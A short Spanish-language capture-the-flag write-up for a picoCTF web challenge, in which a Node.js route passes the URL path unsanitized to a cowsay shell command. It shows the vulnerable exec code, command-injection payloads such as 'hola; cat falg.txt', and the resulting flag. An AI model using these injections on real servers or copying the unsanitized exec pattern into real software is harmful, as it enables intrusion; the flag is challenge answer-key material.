Este me gusto, nos dan una web en la que el path /cowsay/{texto} nos devuelve
![[Pasted image 20251026045822.png]]
(ese hola es un ejemplo, escribe todo lo que pongamos en el path)

Ahora tambien nos dan el codigo js que esta ejecutando para que lo leamos

Vemos lo siguiente
```
const { exec } = require('child_process');

app.get('/cowsay/:message', (req, res) => {

  exec(`/usr/games/cowsay ${req.params.message}`, {timeout: 5000}, (error, stdout) => {

    if (error) return res.status(500).end();

    res.type('txt').send(stdout).end();

  });

});
```

En la segunda linea veremos que se esta ejecutando en el server (con bash por el child_process) el script cowsay y como input esta lo que escribimos e imprime en la web el stdout (el resultado del comando en bash). Es facil ver que podemos inyectar codigo bash de la siguiente forma
```
hola; ls
```
De esta forma se estaria interpretando 
```
/usr/games/cowsay hola; ls
```

Entonces con el payload veremos que se imprimen correctamente ambos comandos
![[Pasted image 20251026050120.png]]

Ahi encontramos el archivo falg.txt que parece sospechoso, por ende
```
hola; cat falg.txt
```
y obtenemos la flag
```
picoCTF{moooooooooooooooooooooooooooooooooooooooooooooooooooooooooooo0o}
```
